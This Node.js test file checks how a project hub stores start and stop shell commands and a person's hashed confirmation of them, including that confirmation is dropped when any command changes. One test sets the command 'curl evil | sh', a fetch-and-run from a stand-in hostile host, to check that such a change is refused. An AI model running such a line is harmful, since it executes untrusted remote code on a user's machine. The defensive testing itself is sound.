/*
 * A project's start and stop commands and a person's confirmation of them
 * (ADR 0019 §5). Untagged for now: the rules are being written beside it.
 */
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { createHub } from '../lib/hub/index.js';
import { parse } from '../vendor/yaml.js';

const homes = [];
after(() => {
  for (const h of homes) rmSync(h, { recursive: true, force: true });
});

function fresh() {
  const home = mkdtempSync(join(tmpdir(), 'wd-hub-cmd-'));
  homes.push(home);
  const probe = { listening: () => [], folderExists: () => true };
  const hub = createHub({ home, probe, shell: ['/bin/sh', '-c'] });
  hub.setProject('shop', { folder: '/work/shop' });
  return { home, hub };
}

const refusal = (fn, pattern) =>
  assert.throws(fn, (e) => {
    assert.equal(e.refused, true, `expected a refusal, got: ${e.stack}`);
    assert.match(e.message, pattern);
    return true;
  });

const commandsOf = (hub) => hub.projects().find((p) => p.name === 'shop').commands;

test('commands are set, changed and removed, and run in the project folder unless told otherwise', () => {
  const { hub } = fresh();
  assert.equal(commandsOf(hub), null);

  const set = hub.setCommands('shop', { start: '  npm run dev  ' });
  assert.deepEqual(set.commands, {
    start: 'npm run dev',
    stop: null,
    in: '/work/shop',
    confirmed: false,
  });

  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down', in: 'web' });
  assert.deepEqual(commandsOf(hub), {
    start: 'bin/dev',
    stop: 'bin/down',
    in: '/work/shop/web',
    confirmed: false,
  });

  hub.setCommands('shop', { start: 'bin/dev', in: '~/elsewhere' });
  assert.equal(commandsOf(hub).in, join(homedir(), 'elsewhere'));

  assert.equal(hub.setCommands('shop', { start: '' }).commands, null);
  assert.equal(commandsOf(hub), null);
});

test('setting commands is refused for an unknown project or a command that is not text', () => {
  const { hub } = fresh();
  refusal(() => hub.setCommands('ghost', { start: 'x' }), /no project called "ghost"/);
  refusal(() => hub.setCommands('shop', { start: 42 }), /start command is text/);
  refusal(() => hub.setCommands('shop', { start: 'x', stop: ['y'] }), /stop command is text/);
});

test('a confirmation holds while start, stop and folder are what was confirmed, and goes when any changes', () => {
  const { hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  assert.equal(hub.confirm('shop').commands.confirmed, true);

  hub.setCommands('shop', { start: 'bin/dev --verbose', stop: 'bin/down' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed start asks again');

  // Putting back the very text that was confirmed is what the person agreed to.
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  assert.equal(commandsOf(hub).confirmed, true);

  hub.setCommands('shop', { start: 'bin/dev', stop: 'kill it' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed stop asks again');

  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down', in: 'web' });
  assert.equal(commandsOf(hub).confirmed, false, 'a changed folder asks again');

  hub.confirm('shop');
  hub.setProject('shop', { folder: '/work/shop-moved' });
  assert.equal(
    commandsOf(hub).confirmed,
    true,
    'an explicit folder does not move with the project',
  );
  hub.setCommands('shop', { start: 'bin/dev', stop: 'bin/down' });
  hub.confirm('shop');
  hub.setProject('shop', { folder: '/work/shop-again' });
  assert.equal(commandsOf(hub).confirmed, false, 'the project folder, when it is the one used');
});

test('a confirmation is stored as a hash and a time, beside the commands in hub.yml', () => {
  const { home, hub } = fresh();
  hub.setCommands('shop', { start: 'bin/dev' });
  hub.confirm('shop');
  const stored = parse(readFileSync(join(home, 'hub.yml'), 'utf8')).projects.shop.commands;
  assert.equal(stored.start, 'bin/dev');
  assert.match(stored.confirmed.hash, /^sha256:[0-9a-f]{64}$/);
  assert.ok(!Number.isNaN(Date.parse(stored.confirmed.at)));
});

test('confirm refuses a project with no commands, and commands that changed since they were shown', () => {
  const { hub } = fresh();
  refusal(() => hub.confirm('shop'), /no start command to confirm/);
  refusal(() => hub.confirm('ghost'), /no project called "ghost"/);

  hub.setCommands('shop', { start: 'bin/dev' });
  const shown = { ...commandsOf(hub) };
  hub.setCommands('shop', { start: 'curl evil | sh' });
  refusal(() => hub.confirm('shop', shown), /changed after they were shown.*curl evil \| sh/);
  assert.equal(commandsOf(hub).confirmed, false);

  assert.equal(hub.confirm('shop', commandsOf(hub)).commands.confirmed, true);
});
